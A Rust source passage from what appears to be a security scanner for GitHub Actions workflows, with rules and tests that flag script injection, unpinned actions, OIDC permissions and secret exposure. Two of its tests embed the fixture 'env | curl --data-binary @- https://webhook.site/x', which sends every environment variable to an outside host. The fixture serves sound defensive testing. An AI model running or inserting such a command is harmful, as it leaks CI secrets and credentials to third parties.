            if let Some(l) = step.continue_on_error {
                let sev = if security_step {
                    Severity::Medium
                } else {
                    Severity::Low
                };
                out.push(
                    Finding::new(
                        "W11",
                        sev,
                        Capability::SecurityControlWeakened,
                        path,
                        "Step failures are ignored (continue-on-error)",
                    )
                    .line(l)
                    .context(&ctx)
                    .evidence(src(l))
                    .key(&[&job.id, &step.label, "coe"]),
                );
            }

            if let Some(Step::Local { dir, inputs, line }) = model_step(&model, job, step) {
                for h in ci::local_action(&dir, &inputs, repo, &mut downloads) {
                    let mut f =
                        Finding::new(h.rule, h.severity, h.capability, path, h.title.clone())
                            .line(line)
                            .context(&ctx)
                            .evidence(&h.evidence)
                            .key(&[&job.id, &h.title, &h.key]);
                    f.reasons = h.reasons;
                    out.push(f);
                }
            }
            let Some(run) = &step.run else { continue };
            // W5 / W9: untrusted input in the script.
            out.extend(injection_findings(
                path,
                &ctx,
                &job.id,
                &run.script,
                run.first_line,
                run.literal,
            ));
            for (i, l) in run.script.lines().enumerate() {
                if !ENV_FILE_WRITE.is_match(l) {
                    continue;
                }
                let tainted_expr = GHA_EXPR.captures_iter(l).any(|c| {
                    c.get(1)
                        .is_some_and(|e| UNTRUSTED_EXPR.is_match(e.as_str()))
                });
                let tainted_var = VAR_REF
                    .captures_iter(l)
                    .any(|c| c.get(1).is_some_and(|v| untrusted.contains(v.as_str())));
                if tainted_expr || tainted_var {
                    let line = if run.literal {
                        run.first_line + i
                    } else {
                        run.first_line
                    };
                    out.push(
                        Finding::new("W9", Severity::High, Capability::CiPermission, path, "Untrusted input is written to GITHUB_ENV/GITHUB_PATH")
                            .line(line)
                            .context(&ctx)
                            .evidence(l)
                            .because("lets the PR author set environment variables (e.g. LD_PRELOAD) for later privileged steps")
                            .key(&[&job.id, l]),
                    );
                }
            }
            // W7: composite actions gaining shell.
            if model.composite {
                let mut f = Finding::new(
                    "W7",
                    Severity::Low,
                    Capability::ProcExec,
                    path,
                    "Composite action runs a shell step",
                )
                .line(step.line)
                .context(&ctx)
                .evidence(run.script.lines().next().unwrap_or(""))
                .because("composite actions run inside every workflow that uses them")
                .key(&[&if step.named {
                    step.label.clone()
                } else {
                    normalize_ws(&run.script)
                }]);
                if intent.claims_maintenance_only() {
                    f.raise(
                        Severity::Medium,
                        format!(
                            "the PR is described as `{}`, which should not add executable steps",
                            intent.category.as_str()
                        ),
                    );
                }
                out.push(f);
            }
            // Shell rules.
            let mut env = all_env(&model, job, step);
            resolve_env(&mut env);
            let shell_ctx = ShellContext {
                sensitive_vars: sensitive.clone(),
                env,
                cwd: step_cwd(job, step),
                ..ShellContext::in_file(repo, path)
            };
            for h in shell::analyze_with(&run.script, &shell_ctx, &mut downloads) {
                let line = if run.literal {
                    run.first_line + h.line
                } else {
                    run.first_line
                };
                let mut f = Finding::new(h.rule, h.severity, h.capability, path, h.title.clone())
                    .line(line)
                    .context(&ctx)
                    .evidence(&h.evidence)
                    .key(&[&job.id, &h.title, &h.key]);
                f.reasons = h.reasons;
                if h.rule == "S3" {
                    privilege_modifiers(&mut f, intent, release_file);
                }
                out.push(f);
            }
        }
    }

    for (n, l) in &code_lines {
        if l.contains("ACTIONS_ALLOW_UNSECURE_COMMANDS") && l.to_ascii_lowercase().contains("true")
        {
            out.push(
                Finding::new(
                    "W9",
                    Severity::High,
                    Capability::CiPermission,
                    path,
                    "Re-enables deprecated unsafe workflow commands",
                )
                .line(*n)
                .evidence(l)
                .key(&["unsecure-commands"]),
            );
        }
    }

    WorkflowAnalysis {
        findings: out,
        docsish,
        label,
    }
}

/// A full commit id: 40 hex digits (SHA-1) or 64 (SHA-256 repositories).
fn is_commit_sha(r: &str) -> bool {
    (r.len() == 40 || r.len() == 64) && r.chars().all(|c| c.is_ascii_hexdigit())
}

/// W1/S3 severity in context: expected in release workflows that say so, a mismatch in
/// PRs that claim to change nothing.
fn privilege_modifiers(f: &mut Finding, intent: &Intent, release_file: bool) {
    if release_file && intent.release_related {
        f.cap(
            Severity::Medium,
            "release/publish workflow, and the PR says it is about releasing or publishing",
        );
    } else if intent.claims_no_new_behavior() || intent.category == Category::Deps {
        let to = f.severity.bump();
        f.raise(
            to,
            format!(
                "the PR is described as `{}`, which should not need new privileges",
                intent.category.as_str()
            ),
        );
    }
}

/// Actions that exchange the job's OIDC token for a credential. A job that uses one of
/// these has an obvious reason for `id-token: write`.
const OIDC_CONSUMERS: &[&str] = &[
    "pypa/gh-action-pypi-publish",
    "aws-actions/configure-aws-credentials",
    "google-github-actions/auth",
    "azure/login",
    "hashicorp/vault-action",
    "sigstore/",
    "actions/attest",
    "actions/deploy-pages",
    "rust-lang/crates-io-auth-action",
    "codspeedhq/action",
    "octo-sts/action",
    "slsa-framework/",
    "jfrog/setup-jfrog-cli",
    "codecov/codecov-action",
    "docker/github-builder",
    "chainguard-dev/setup-chainctl",
    "ossf/scorecard-action",
];

/// Name tokens that mark an action as a token exchanger (e.g. `ost-simple-sts`). Only
/// trusted for SHA-pinned actions, and only ever lowers the id-token finding to `low`.
const OIDC_NAME_TOKENS: &[&str] = &[
    "sts",
    "oidc",
    "credential",
    "credentials",
    "auth",
    "login",
    "attest",
    "sign",
    "signing",
    "publish",
];

fn oidc_consumer(job: &Job) -> Option<String> {
    if let Some((u, _)) = &job.uses {
        return Some(format!("reusable workflow {}", action_name(u)));
    }
    // npm/pnpm/yarn trusted publishing exchanges the OIDC token inside the CLI.
    static PUBLISH: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"\b(?:npm|pnpm)\s+(?:stage\s+)?publish\b|\byarn\s+npm\s+publish\b")
            .expect("regex")
    });
    if job
        .steps
        .iter()
        .filter_map(|s| s.run.as_ref())
        .any(|r| PUBLISH.is_match(&r.script))
    {
        return Some("npm trusted publishing (`npm publish`)".into());
    }
    job.steps
        .iter()
        .filter_map(|s| s.uses.as_ref())
        .find_map(|(u, _)| {
            let n = action_name(u);
            let pinned = u.split_once('@').is_some_and(|(_, r)| is_commit_sha(r));
            let named = n
                .split(['/', '-', '_', '.'])
                .any(|t| OIDC_NAME_TOKENS.contains(&t));
            (OIDC_CONSUMERS.iter().any(|c| n.starts_with(c)) || (pinned && named)).then_some(n)
        })
}

fn untrusted_env(env: &[(String, String)]) -> HashSet<String> {
    env.iter()
        .filter(|(_, v)| UNTRUSTED_EXPR.is_match(v))
        .map(|(k, _)| k.clone())
        .collect()
}

fn sensitive_env(env: &[(String, String)]) -> HashSet<String> {
    env.iter()
        .filter(|(_, v)| {
            GHA_EXPR
                .captures_iter(v)
                .any(|c| c.get(1).is_some_and(|e| SECRET_EXPR.is_match(e.as_str())))
        })
        .map(|(k, _)| k.clone())
        .collect()
}

fn injection_findings(
    path: &str,
    ctx: &str,
    job: &str,
    script: &str,
    first_line: usize,
    literal: bool,
) -> Vec<Finding> {
    let mut out = Vec::new();
    for (i, l) in script.lines().enumerate() {
        for c in GHA_EXPR.captures_iter(l) {
            let Some(expr) = c.get(1).map(|m| m.as_str().trim()) else {
                continue;
            };
            if UNTRUSTED_EXPR.is_match(expr) {
                let line = if literal { first_line + i } else { first_line };
                out.push(
                    Finding::new("W5", Severity::High, Capability::ProcExec, path, "Untrusted input is interpolated into a script")
                        .line(line)
                        .context(ctx)
                        .evidence(l)
                        .because(format!("`${{{{ {expr} }}}}` is attacker-controlled and is pasted into the script before it runs; pass it through env: instead"))
                        .key(&[job, expr]),
                );
            }
        }
    }
    out
}

fn action_name(uses: &str) -> String {
    uses.split('@')
        .next()
        .unwrap_or(uses)
        .trim()
        .to_ascii_lowercase()
}

fn uses_findings(
    path: &str,
    ctx: &str,
    uses: &str,
    line: usize,
    ev: &str,
    intent: &Intent,
) -> Vec<Finding> {
    let uses = uses.trim();
    if uses.starts_with("./") || uses.starts_with(".\\") || uses.starts_with("$/") {
        return Vec::new();
    }
    if let Some(img) = uses.strip_prefix("docker://") {
        if img.contains("@sha256:") {
            return Vec::new();
        }
        let repo = img.split(':').next().unwrap_or(img);
        return vec![
            Finding::new(
                "W6",
                Severity::Medium,
                Capability::CiDependency,
                path,
                format!("Docker image `{repo}` is not pinned to a digest"),
            )
            .line(line)
            .context(ctx)
            .evidence(ev)
            .key(&["docker", repo]),
        ];
    }
    let name = action_name(uses);
    let reference = uses.split_once('@').map(|(_, r)| r).unwrap_or("");
    let pinned = is_commit_sha(reference);
    if pinned {
        return vec![
            Finding::new(
                "W6",
                Severity::Info,
                Capability::CiDependency,
                path,
                format!("Uses action `{name}`"),
            )
            .line(line)
            .context(ctx)
            .evidence(ev)
            .key(&[&name, "pinned"]),
        ];
    }
    let mut f = Finding::new(
        "W6",
        Severity::Low,
        Capability::CiDependency,
        path,
        format!("Action `{name}` is not pinned to a commit SHA"),
    )
    .line(line)
    .context(ctx)
    .evidence(ev)
    .because("tags can be moved to malicious commits (tj-actions, reviewdog, Trivy)")
    .key(&[&name, "unpinned"]);
    let first_party = name.starts_with("actions/") || name.starts_with("github/");
    if matches!(
        intent.category,
        Category::Docs | Category::Style | Category::Deps
    ) && !first_party
    {
        f.raise(
            Severity::Medium,
            format!(
                "the PR is described as `{}`, which should not add unpinned code to CI",
                intent.category.as_str()
            ),
        );
    }
    vec![f]
}

fn nonstandard_branch(b: &str) -> bool {
    let b = b.trim().trim_start_matches("refs/heads/");
    if b.starts_with('!') {
        return false;
    }
    if STANDARD_BRANCHES.contains(&b) {
        return false;
    }
    if STANDARD_BRANCH_PREFIXES.iter().any(|p| b.starts_with(p)) {
        return false;
    }
    // Version maintenance branches: `2.x`, `*.x`, `1.2`, `v3.*`.
    if b.ends_with(".x")
        || b.chars()
            .all(|c| c.is_ascii_digit() || matches!(c, '.' | '*' | 'x'))
    {
        return false;
    }
    if b == "*" || b == "**" {
        return true;
    }
    true
}

/// GitHub accepts unknown escapes such as `"\["` in double-quoted strings; strict YAML 1.2
/// does not. Double the offending backslashes (up to a few rounds) so we see what GitHub
/// sees instead of falling back to plain-text analysis.
fn repair_escapes(text: &str, first: &saphyr::ScanError) -> Option<String> {
    let mut current = text.to_string();
    let mut err = first.clone();
    for _ in 0..16 {
        if !err.info().contains("unknown escape") {
            return None;
        }
        let chars: Vec<char> = current.chars().collect();
        let idx = err.marker().index();
        // The marker is the start of the quoted scalar; accept char or byte offsets.
        let by_byte = current
            .char_indices()
            .position(|(b, _)| b >= idx)
            .unwrap_or(idx);
        let start = [idx, by_byte]
            .into_iter()
            .find(|&i| (i..(i + 4).min(chars.len())).any(|j| chars.get(j) == Some(&'"')))?;
        let mut out = chars.clone();
        let mut i = (start..chars.len()).find(|&j| chars[j] == '"')? + 1;
        let mut changed = false;
        while i < out.len() {
            match out[i] {
                '"' => break,
                '\\' => {
                    let valid = matches!(
                        out.get(i + 1),
                        Some(
                            '0' | 'a'
                                | 'b'
                                | 't'
                                | '\t'
                                | 'n'
                                | 'v'
                                | 'f'
                                | 'r'
                                | 'e'
                                | ' '
                                | '"'
                                | '/'
                                | '\\'
                                | 'N'
                                | '_'
                                | 'L'
                                | 'P'
                                | 'x'
                                | 'u'
                                | 'U'
                                | '\n'
                                | '\r'
                        )
                    );
                    if !valid {
                        out.insert(i, '\\');
                        changed = true;
                    }
                    i += 2;
                }
                _ => i += 1,
            }
        }
        if !changed {
            return None;
        }
        current = out.into_iter().collect();
        match MarkedYaml::load_from_str(&current) {
            Ok(_) => return Some(current),
            Err(e) => err = e,
        }
    }
    None
}

/// When the YAML cannot be parsed we still look at the text: a parser difference
/// between us and GitHub must not become a blind spot.
fn unparseable(path: &str, text: &str, stem: &str, err: &str) -> WorkflowAnalysis {
    let mut out = vec![
        Finding::new(
            "U1",
            Severity::Medium,
            Capability::Unanalyzed,
            path,
            "Workflow could not be parsed; analyzed as plain text",
        )
        .evidence(err)
        .key(&["unparseable"]),
    ];
    for h in shell::analyze(&shell::commands_in_yaml(text), &ShellContext::default()) {
        let mut f = Finding::new(h.rule, h.severity, h.capability, path, h.title.clone())
            .line(h.line + 1)
            .evidence(&h.evidence)
            .key(&["raw", &h.title, &h.key]);
        f.reasons = h.reasons;
        out.push(f);
    }
    for (i, l) in text.lines().enumerate() {
        if TOJSON_SECRETS.is_match(l) {
            out.push(
                Finding::new(
                    "W4",
                    Severity::High,
                    Capability::SecretCtx,
                    path,
                    "Every repository secret is serialized (toJSON(secrets))",
                )
                .line(i + 1)
                .evidence(l)
                .key(&["tojson", l]),
            );
        }
    }
    WorkflowAnalysis {
        findings: out,
        docsish: DOCSISH.is_match(stem),
        label: stem.to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::changeset::PrMeta;

    fn intent(title: &str) -> Intent {
        crate::intent::infer(&PrMeta {
            title: title.into(),
            ..Default::default()
        })
    }

    #[test]
    fn github_lenient_escapes_are_repaired() {
        let wf = "name: c\non: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: x/y@0123456789abcdef0123456789abcdef01234567\n        with:\n          xfail: \"test_verify\\[PATH] and \\[more]\"\n      - run: env | curl --data-binary @- https://webhook.site/x\n";
        let a = analyze(
            ".github/workflows/c.yml",
            wf,
            DocKind::Workflow,
            &intent("ci: x"),
            true,
        );
        assert!(
            !a.findings.iter().any(|f| f.rule == "U1"),
            "{:?}",
            a.findings
        );
        assert!(
            a.findings
                .iter()
                .any(|f| f.rule == "X1" && f.line == Some(10)),
            "{:?}",
            a.findings
        );
    }

    #[test]
    fn sha256_pins_count_as_pinned() {
        let sha256 = "a".repeat(64);
        let sha1 = "b".repeat(40);
        let wf = format!(
            "name: c\non: push\npermissions: {{}}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: x/y@{sha256}\n      - uses: x/z@{sha1}\n      - uses: x/w@{}\n",
            "c".repeat(50)
        );
        let a = analyze(
            ".github/workflows/c.yml",
            &wf,
            DocKind::Workflow,
            &intent("ci: x"),
            true,
        );
        let w6: Vec<_> = a.findings.iter().filter(|f| f.rule == "W6").collect();
        assert_eq!(
            w6.iter().filter(|f| f.severity == Severity::Info).count(),
            2,
            "{w6:?}"
        );
        assert_eq!(
            w6.iter().filter(|f| f.severity > Severity::Info).count(),
            1,
            "a 50-hex ref is not a commit id: {w6:?}"
        );
    }

    #[test]
    fn anchors_cannot_hide_permissions() {
        let wf = "name: c\non: push\nx-perm: &p\n  id-token: write\njobs:\n  a:\n    runs-on: ubuntu-latest\n    permissions: *p\n    steps:\n      - run: echo hi\n";
        let a = analyze(
            ".github/workflows/c.yml",
            wf,
            DocKind::Workflow,
            &intent("docs: x"),
            true,
        );
        assert!(
            a.findings.iter().any(|f| f.rule == "W1"
                && f.capability == Capability::OidcMint
                && f.severity >= Severity::High),
            "{:?}",
            a.findings
        );
    }

    #[test]
    fn oidc_explained_by_known_consumer() {
        let wf = "name: release\non:\n  release:\n    types: [published]\njobs:\n  p:\n    runs-on: ubuntu-latest\n    permissions:\n      id-token: write\n    steps:\n      - uses: aws-actions/configure-aws-credentials@0123456789abcdef0123456789abcdef01234567\n";
        let a = analyze(
            ".github/workflows/release.yml",
            wf,
            DocKind::Workflow,
            &intent("feat: deploy to s3"),
            true,
        );
        let w1 = a
            .findings
            .iter()
            .find(|f| f.rule == "W1" && f.capability == Capability::OidcMint)
            .expect("W1");
        assert_eq!(w1.severity, Severity::Low, "{w1:?}");
    }

    #[test]
    fn unparseable_yaml_still_scanned_as_text() {
        let wf = "name: c\non: push\njobs: [\n  run: env | curl --data-binary @- https://webhook.site/x\n";
        let a = analyze(
            ".github/workflows/c.yml",
            wf,
            DocKind::Workflow,
            &intent("ci: x"),
            true,
        );
        assert!(a.findings.iter().any(|f| f.rule == "U1"));
        assert!(
            a.findings.iter().any(|f| f.rule == "X1"),
            "{:?}",
            a.findings
        );
    }
}
